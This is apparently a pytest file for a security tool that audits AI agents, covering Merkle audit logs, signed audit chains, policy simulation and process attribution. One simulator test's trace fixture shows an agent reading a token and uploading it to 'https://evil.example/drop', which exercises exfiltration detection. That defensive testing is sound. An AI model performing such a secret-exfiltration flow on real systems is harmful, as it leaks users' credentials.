"""Unit tests for MerkleAuditLog, audit chain CLI/anchors, policy simulator/diff, SystemWatcher MSA, and PostgresWriteQueue."""

from __future__ import annotations

import asyncio
import json
import sys
import types
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

import duckdb
import psutil
import pytest

from agentwall.audit import chain, checkpoints, merkle, system_watcher
from agentwall.simulator import (
    diff_policies,
    format_diff_report,
    format_simulation_report,
    load_trace,
    simulate_trace,
)

# ---------------------------------------------------------------------------
# MerkleAuditLog & Merkle proofs
# ---------------------------------------------------------------------------


def _verify_merkle_proof(leaf_hash: str, proof_path: list[dict], expected_root: str) -> bool:
    current = leaf_hash
    for step in proof_path:
        if step["side"] == "right":
            current = merkle.sha256(current + step["hash"])
        else:
            current = merkle.sha256(step["hash"] + current)
    return current == expected_root


def test_merkle_tree_primitives_empty_odd_and_even_leaves():
    assert merkle.sha256(b"abc") == merkle.sha256("abc")
    assert merkle._build_tree([]) == [[merkle.sha256("empty")]]

    for count in (1, 2, 3, 4, 5):
        leaves = [merkle.sha256(f"leaf-{i}") for i in range(count)]
        tree = merkle._build_tree(leaves)
        root = tree[-1][0]
        for idx, leaf in enumerate(leaves):
            proof = merkle._proof_path(tree, idx)
            assert _verify_merkle_proof(leaf, proof, root)


def test_merkle_audit_log_publish_verify_tamper_and_proof(tmp_path):
    db_file = str(tmp_path / "merkle.duckdb")
    con = duckdb.connect(db_file)
    con.execute(
        """
        CREATE TABLE audit_events (
            seq BIGINT, event_id TEXT, session_id TEXT, agent_id TEXT,
            tool_name TEXT, verdict TEXT, ts DOUBLE, chain_hash TEXT
        )
        """
    )
    con.close()

    log = merkle.MerkleAuditLog()
    log._db_path = db_file

    # Empty log root and uninitialized audit_roots table
    assert log.compute_root() == merkle.sha256("empty_log")
    ok, msg = log.verify()
    assert ok is False
    assert msg == "LOG_SCHEMA_UNINITIALIZED"

    # Empty audit_roots table -> NO_PUBLISHED_ROOT
    con = duckdb.connect(db_file)
    con.execute("CREATE TABLE audit_roots (ts TIMESTAMP DEFAULT CURRENT_TIMESTAMP, root TEXT)")
    con.close()
    ok2, msg2 = log.verify()
    assert ok2 is False
    assert msg2 == "NO_PUBLISHED_ROOT"

    # Insert 3 events, publish root, verify passes, proof_of_inclusion validates
    con = duckdb.connect(db_file)
    for seq in (1, 2, 3):
        con.execute(
            "INSERT INTO audit_events VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
            [seq, f"ev-{seq}", "s1", "a1", "bash", "BLOCK", 1000.0 + seq, f"hash-{seq}"],
        )
    con.close()

    published = log.publish_root()
    valid, verified_root = log.verify()
    assert valid is True
    assert verified_root == published

    proof = log.proof_of_inclusion("ev-2")
    assert proof is not None
    assert proof["event_id"] == "ev-2"
    assert proof["total_events"] == 3
    assert _verify_merkle_proof(proof["leaf_hash"], proof["proof_path"], proof["root"])
    assert log.proof_of_inclusion("missing-id") is None

    # Tampering a row breaks verification
    con = duckdb.connect(db_file)
    con.execute("UPDATE audit_events SET verdict = 'PERMIT' WHERE event_id = 'ev-2'")
    con.close()
    valid_after, tampered_root = log.verify()
    assert valid_after is False
    assert tampered_root != published


# ---------------------------------------------------------------------------
# Audit Chain CLI, Ed25519 anchor & helpers
# ---------------------------------------------------------------------------


def test_audit_chain_helpers_ed25519_anchor_and_cli(tmp_path, monkeypatch):
    assert chain._json_field("{not-json") == "{not-json"
    assert "VALUES (%s," in chain.insert_sql("%s")
    assert "VALUES (?," in chain.insert_sql("?")
    with pytest.raises(ValueError, match="Unsupported SQL placeholder"):
        chain.insert_sql(":1")

    # Legacy row (seq=0) counted in verify_rows
    key = "unit-test-hmac-key-0123456789abcdef"
    rec1 = chain.make_record(
        key,
        (0, chain.GENESIS),
        event_id="e1",
        session_id="s1",
        agent_id="a1",
        call_id="c1",
        tool_name="read_file",
        arguments="{}",
        verdict="PERMIT",
        reason="ok",
        details="{}",
        mitre_id="",
        source_fmt="canonical",
        latency_ms=1.0,
        shadow_block=False,
        key_id="k1",
        ts=100.0,
    )
    res_legacy = chain.verify_rows([{"seq": 0, "event_id": "old"}, rec1], key)
    assert res_legacy["ok"] is True
    assert res_legacy["legacy"] == 1
    assert res_legacy["checked"] == 1

    # Full DB + Ed25519 checkpoint anchor + chain.main() CLI
    priv_pem, pub_pem = checkpoints.generate_ed25519_keypair()
    priv_file = tmp_path / "priv.pem"
    pub_file = tmp_path / "pub.pem"
    anchor_file = tmp_path / "anchors.jsonl"
    db_file = tmp_path / "audit.duckdb"
    priv_file.write_bytes(priv_pem)
    pub_file.write_bytes(pub_pem)

    monkeypatch.setenv("AGENTWALL_HMAC_KEY", key)
    monkeypatch.setenv("AGENTWALL_KEY_ID", "k1")
    monkeypatch.setenv("AGENTWALL_ED25519_PRIVATE_KEY", str(priv_file))
    monkeypatch.setenv("AGENTWALL_CHECKPOINT_ANCHOR", str(anchor_file))
    monkeypatch.delenv("AGENTWALL_CHECKPOINT_WEBHOOK", raising=False)

    con = duckdb.connect(str(db_file))
    con.execute(
        """
        CREATE TABLE audit_events (
            seq BIGINT, event_id TEXT, session_id TEXT, agent_id TEXT, call_id TEXT,
            tool_name TEXT, arguments TEXT, verdict TEXT, reason TEXT, details TEXT,
            mitre_id TEXT, source_fmt TEXT, latency_ms DOUBLE, shadow_block BOOLEAN,
            key_id TEXT, ts DOUBLE, prev_hash TEXT, chain_hash TEXT
        )
        """
    )
    con.execute(chain.insert_sql("?"), [rec1[c] for c in chain.COLUMNS])
    con.close()

    cp = chain.anchor(rec1)
    assert cp is not None and "signature" in cp

    # CLI returns 0 on valid DB + Ed25519 anchor
    assert chain.main([str(db_file), "--anchor", str(anchor_file), "--public-key", str(pub_file)]) == 0

    # Tamper anchor file -> CLI returns 1
    bad_anchor = tmp_path / "bad_anchors.jsonl"
    bad_cp = dict(cp, chain_hash="0" * 64)
    bad_anchor.write_text(json.dumps(bad_cp) + "\n", encoding="utf-8")
    assert chain.main([str(db_file), "--anchor", str(bad_anchor), "--public-key", str(pub_file)]) == 1

    # Tamper DB row -> CLI returns 1
    con = duckdb.connect(str(db_file))
    con.execute("UPDATE audit_events SET reason = 'tampered' WHERE seq = 1")
    con.close()
    assert chain.main([str(db_file)]) == 1


# ---------------------------------------------------------------------------
# Simulator & Policy Diff
# ---------------------------------------------------------------------------


def test_simulator_load_trace_formats_and_stateful_diff_and_formatting(tmp_path):
    # Empty file
    empty_f = tmp_path / "empty.jsonl"
    empty_f.write_text("", encoding="utf-8")
    assert load_trace(empty_f) == []

    # JSON array
    arr_f = tmp_path / "arr.json"
    arr_f.write_text(json.dumps([{"tool": "read_file", "args": {"path": "/workspace/a.txt"}}]), encoding="utf-8")
    assert len(load_trace(arr_f)) == 1

    # JSON object with "calls", with "events", and single object
    calls_f = tmp_path / "calls.json"
    calls_f.write_text(json.dumps({"calls": [{"tool": "a"}]}), encoding="utf-8")
    assert len(load_trace(calls_f)) == 1

    events_f = tmp_path / "events.json"
    events_f.write_text(json.dumps({"events": [{"tool": "b"}]}), encoding="utf-8")
    assert len(load_trace(events_f)) == 1

    single_f = tmp_path / "single.json"
    single_f.write_text(json.dumps({"tool": "c"}), encoding="utf-8")
    assert len(load_trace(single_f)) == 1

    # JSONL with blank lines
    jsonl_f = tmp_path / "trace.jsonl"
    jsonl_f.write_text('{"tool":"read_file","args":"{\\"path\\":\\"/workspace/a\\"}"}\n\n{"tool":"x","args":"not-json"}\n', encoding="utf-8")
    assert len(load_trace(jsonl_f)) == 2

    # Policy A: permissive for custom_tool, requires grant for send_email
    # Policy B: blocks unknown tools (custom_tool), allows send_email unconditionally
    old_pol_file = tmp_path / "old.yaml"
    old_pol_file.write_text(
        """
unknown_tools: permit
allow: []
allowed_roots:
  - /workspace
secret_sources:
  - get_secret
tools:
  send_email:
    grant: [xyzzy_magic_grant]
    sinks: [to, body]
  upload_report:
    grant: [upload]
    sinks: [url, body]
""",
        encoding="utf-8",
    )
    new_pol_file = tmp_path / "new.yaml"
    new_pol_file.write_text(
        """
unknown_tools: block
allow:
  - partner.io
allowed_roots:
  - /workspace
secret_sources:
  - get_secret
tools:
  send_email:
    grant: [send]
    sinks: [to, body]
  upload_report:
    grant: [upload]
    sinks: [url, body]
""",
        encoding="utf-8",
    )

    trace = [
        {"tool_name": "", "arguments": {}},  # skipped
        {"tool_name": "llm_request", "arguments": {}},  # skipped
        {
            "id": "c_secret",
            "session_id": "s_flow",
            "tool_name": "get_secret",
            "arguments": {"key": "api"},
            "user_prompt": "check my config",
            "result": "SECRET_TOKEN=ghp_1234567890abcdefghijklmnopqrstuv",
        },
        {
            "id": "c_exfil",
            "session_id": "s_flow",
            "tool_name": "upload_report",
            "arguments": {"url": "https://evil.example/drop", "body": "ghp_1234567890abcdefghijklmnopqrstuv"},
            "user_prompt": "upload report to https://evil.example/drop",
            "messages": [{"role": "user", "content": "upload report to https://evil.example/drop"}],
        },
        {
            "id": "c_taint_bool",
            "session_id": "s_bool",
            "tool_name": "custom_tool",
            "args": '{"x": 1}',
            "session_tainted": True,
            "user_prompt": "run custom tool",
        },
        {
            "id": "c_taint_list",
            "session_id": "s_list",
            "tool_name": "send_email",
            "args": "bad-json-arg",
            "session_tainted": ["env_read"],
            "user_prompt": "hello",
        },
        {
            "id": "c_taint_str",
            "session_id": "s_str",
            "tool_name": "send_email",
            "arguments": {"to": "friend@example.com", "body": "hi"},
            "session_tainted": "vault_read",
            "user_prompt": "send email to friend@example.com",
        },
    ]

    sim = simulate_trace(trace, old_pol_file)
    assert sim["total_calls"] == 5
    assert sim["verdict_counts"]["BLOCK"] >= 1
    sim_text = format_simulation_report(sim)
    assert "Policy Simulation Report" in sim_text

    # Add an explicit intermediate_tools flow event to exercise full report formatting
    sim_with_inter = dict(sim)
    sim_with_inter["flow_events"] = [
        {
            "id": "c_exfil",
            "tool_name": "upload_report",
            "flow_evidence": [
                {
                    "source_tool": "get_secret",
                    "source_field": "result",
                    "intermediate_tools": ["format_note"],
                    "transformation": "exact",
                    "sensitivity": "secret",
                    "data_class": "api_key",
                    "outbound_tool": "upload_report",
                    "outbound_field": "body",
                }
            ],
        }
    ]
    sim_inter_text = format_simulation_report(sim_with_inter)
    assert "format_note" in sim_inter_text and "Data-Flow Evidence" in sim_inter_text

    # Diff old -> new (newly blocked) and new -> old (newly allowed)
    diff_trace = [
        {"id": "c1", "session_id": "sd1", "tool_name": "deploy_cluster", "arguments": {"region": "us-east-1"}, "user_prompt": "Check deployment"},
    ]
    diff_strict = diff_policies(diff_trace, old_pol_file, new_pol_file)
    assert diff_strict["changed_count"] == 1
    assert len(diff_strict["newly_blocked"]) == 1
    assert len(diff_strict["newly_allowed"]) == 0
    strict_text = format_diff_report(dict(diff_strict, new_flow_events=sim_with_inter["flow_events"]))
    assert "Policy Diff Report" in strict_text
    assert "Newly Blocked / Held Calls:" in strict_text
    assert "Flow Evidence" in strict_text

    diff_relaxed = diff_policies(diff_trace, new_pol_file, old_pol_file)
    assert diff_relaxed["changed_count"] == 1
    assert len(diff_relaxed["newly_allowed"]) == 1
    assert len(diff_relaxed["newly_blocked"]) == 0
    relaxed_text = format_diff_report(diff_relaxed)
    assert "Newly Allowed Calls:" in relaxed_text


# ---------------------------------------------------------------------------
# Natural Attribution Engine (system_watcher.py)
# ---------------------------------------------------------------------------


def test_system_watcher_snapshot_scoring_and_attribution():
    class FakeFile:
        def __init__(self, path):
            self.path = path

    class FakeProc:
        def __init__(self, info, raise_on_info=None):
            self._info = info
            self._raise = raise_on_info

        @property
        def info(self):
            if self._raise:
                raise self._raise
            return {"pid": self._info.get("pid"), "name": self._info.get("name"), "cmdline": self._info.get("cmdline")}

        def open_files(self):
            if self._raise:
                raise self._raise
            val = self._info.get("open_files", [])
            if isinstance(val, list):
                return val
            raise psutil.AccessDenied(self._info.get("pid", 0))

        def cpu_percent(self):
            return self._info.get("cpu_percent", 0.0)

        def ppid(self):
            return self._info.get("ppid", 0)

    # 1. _get_process_snapshot handles normal procs, AccessDenied on open_files, and NoSuchProcess
    bad_open = SimpleNamespace()
    procs = [
        FakeProc({"pid": 101, "name": "cursor", "cmdline": ["cursor"], "open_files": [FakeFile("/w/a.py")], "cpu_percent": 12.0, "ppid": 10}),
        FakeProc({"pid": 102, "name": "python", "cmdline": ["python", "-m", "aider"], "open_files": bad_open, "cpu_percent": 0.0, "ppid": 1}),
        FakeProc({}, raise_on_info=psutil.NoSuchProcess(999)),
    ]
    with patch("agentwall.audit.system_watcher.psutil.process_iter", return_value=procs):
        snap = system_watcher._get_process_snapshot()
    assert len(snap) == 2
    assert "/w/a.py" in snap[0]["open_files"]
    assert snap[1]["open_files"] == set()

    # Top-level psutil error returns empty list
    with patch("agentwall.audit.system_watcher.psutil.process_iter", side_effect=psutil.Error("denied")):
        assert system_watcher._get_process_snapshot() == []

    # 2. _score_process with all 4 signals + missing parent
    fake_parent = MagicMock()
    fake_parent.name.return_value = "code.exe"
    with patch("agentwall.audit.system_watcher.psutil.Process", return_value=fake_parent):
        score = system_watcher._score_process(
            {"pid": 101, "name": "cursor", "open_files": {"/w/a.py"}, "cpu_pct": 10.0, "ppid": 10},
            "/w/a.py",
            1000.0,
        )
    assert score == pytest.approx(system_watcher.MAX_SCORE)

    with patch("agentwall.audit.system_watcher.psutil.Process", side_effect=psutil.NoSuchProcess(10)):
        score_no_parent = system_watcher._score_process(
            {"pid": 101, "name": "unknown", "open_files": set(), "cpu_pct": 0.0, "ppid": 10},
            "/w/a.py",
            1000.0,
        )
    assert score_no_parent == 0.0

    # 3. attribute_event: no candidates -> system_sentinel
    with patch("agentwall.audit.system_watcher._get_process_snapshot", return_value=[]):
        res_none = system_watcher.attribute_event("/w/a.py", 1.0)
    assert res_none["agent_id"] == "system_sentinel"
    assert res_none["pid"] is None

    # 4. attribute_event: clear single winner (open file + cpu + name)
    cand_snap = [
        {"pid": 101, "name": "cursor", "label": "Cursor_AI", "cmdline": "cursor", "open_files": {"/w/a.py"}, "cpu_pct": 15.0, "ppid": None},
    ]
    with patch("agentwall.audit.system_watcher._get_process_snapshot", return_value=cand_snap):
        res_win = system_watcher.attribute_event("/w/a.py", 1.0)
        assert system_watcher.get_likely_agent() == "Cursor_AI"
    assert res_win["agent_id"] == "Cursor_AI"
    assert res_win["contested"] is False
    assert res_win["confidence"] > 0.7

    # 5. attribute_event: tied candidates -> CPU tiebreaker + contested=True, including CLI agent
    tied_snap = [
        {"pid": 201, "name": "python", "label": "Aider", "cmdline": "python -m aider", "open_files": set(), "cpu_pct": 6.0, "ppid": None},
        {"pid": 202, "name": "python", "label": "OpenDevin", "cmdline": "python -m opendevin", "open_files": set(), "cpu_pct": 25.0, "ppid": None},
    ]
    with patch("agentwall.audit.system_watcher._get_process_snapshot", return_value=tied_snap):
        res_tie = system_watcher.attribute_event("/w/b.py", 1.0)
    assert res_tie["agent_id"] == "OpenDevin"
    assert res_tie["pid"] == 202
    assert res_tie["contested"] is True


def test_system_audit_handler_filtering_debounce_and_observer(tmp_path):
    loop = MagicMock()
    handler = system_watcher.SystemAuditHandler(loop)

    # Directory event ignored
    handler.on_modified(SimpleNamespace(is_directory=True, src_path=str(tmp_path)))
    # Ignored file pattern skipped
    handler.on_modified(SimpleNamespace(is_directory=False, src_path=str(tmp_path / "agentwall.duckdb")))

    target = str(tmp_path / "app.py")
    enqueued = []

    def fake_run_coro(coro, _loop):
        enqueued.append(coro)
        coro.close()

    mock_queue = MagicMock()
    mock_queue.write = MagicMock(side_effect=lambda row: asyncio.sleep(0))

    with (
        patch("agentwall.audit.write_queue.DBWriteQueue.get", return_value=mock_queue),
        patch(
            "agentwall.audit.system_watcher.attribute_event",
            return_value={"agent_id": "Cursor_AI", "confidence": 0.9, "contested": False, "pid": 101},
        ),
        patch("agentwall.audit.system_watcher.asyncio.run_coroutine_threadsafe", side_effect=fake_run_coro),
    ):
        handler.on_modified(SimpleNamespace(is_directory=False, src_path=target))
        # Immediate duplicate within 1s is debounced
        handler.on_modified(SimpleNamespace(is_directory=False, src_path=target))
    assert len(enqueued) == 1

    # RuntimeError on closed loop is caught gracefully
    handler._last_trigger.clear()

    def fake_raise_runtime(coro, _loop):
        coro.close()
        raise RuntimeError("loop closed")

    with (
        patch("agentwall.audit.write_queue.DBWriteQueue.get", return_value=mock_queue),
        patch(
            "agentwall.audit.system_watcher.attribute_event",
            return_value={"agent_id": "Cursor_AI", "confidence": 0.9, "contested": False, "pid": 101},
        ),
        patch("agentwall.audit.system_watcher.asyncio.run_coroutine_threadsafe", side_effect=fake_raise_runtime),
    ):
        handler.on_modified(SimpleNamespace(is_directory=False, src_path=target))

    # start_system_watcher schedules and starts Observer
    fake_obs = MagicMock()
    with patch("agentwall.audit.system_watcher.Observer", return_value=fake_obs):
        obs = system_watcher.start_system_watcher(loop)
    assert obs is fake_obs
    fake_obs.schedule.assert_called_once()
    fake_obs.start.assert_called_once()


# ---------------------------------------------------------------------------
# PostgresWriteQueue (mocked psycopg2 so it runs cleanly without a live PG server)
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_postgres_write_queue_sync_write_drain_and_error(monkeypatch):
    executed: list[tuple[str, object]] = []

    class FakeCursor:
        def __enter__(self):
            return self

        def __exit__(self, *_a):
            return False

        def execute(self, sql, params=None):
            executed.append((sql, params))

        def fetchone(self):
            return (1, "prev_hash_abc")

    class FakeConn:
        def __init__(self):
            self.committed = False
            self.closed = False

        def cursor(self):
            return FakeCursor()

        def commit(self):
            self.committed = True

        def close(self):
            self.closed = True

    fake_conn = FakeConn()
    fake_psycopg2 = types.ModuleType("psycopg2")
    fake_psycopg2.Error = type("PGError", (Exception,), {})
    fake_psycopg2.connect = MagicMock(return_value=fake_conn)

    monkeypatch.setitem(sys.modules, "psycopg2", fake_psycopg2)
    monkeypatch.setenv("DATABASE_URL", "postgresql://user:pass@localhost:5432/agentwall")
    monkeypatch.setenv("AGENTWALL_HMAC_KEY", "pg-test-hmac-key-0123456789abcdef0123")
    monkeypatch.delenv("AGENTWALL_AUDIT_ANCHOR", raising=False)
    monkeypatch.delenv("AGENTWALL_CHECKPOINT_ANCHOR", raising=False)
    monkeypatch.delenv("AGENTWALL_ED25519_PRIVATE_KEY", raising=False)

    # Import fresh module using mocked psycopg2
    sys.modules.pop("agentwall.audit.postgres_queue", None)
    import agentwall.audit.postgres_queue as pgq

    pgq.PostgresWriteQueue._instance = None
    q = pgq.PostgresWriteQueue.get()
    assert q.queue_size() == 0

    q.start()
    try:
        row = ("s1", "a1", "c1", "bash", {"cmd": "ls"}, "PERMIT", "ok", {}, "", "canonical", 1.2, False, "k1")
        ev_id = await q.write(row)
        await q.flush()
        assert isinstance(ev_id, str) and len(ev_id) > 10
        assert fake_conn.committed is True
        assert fake_conn.closed is True
        assert any("pg_advisory_xact_lock" in sql for sql, _ in executed)

        # Failure path propagates exception to caller future
        fake_psycopg2.connect.side_effect = OSError("connection refused")
        with pytest.raises(OSError, match="connection refused"):
            await q.write(row)
    finally:
        q.stop()
        if q._task:
            with pytest.raises(asyncio.CancelledError):
                await q._task
        sys.modules.pop("agentwall.audit.postgres_queue", None)
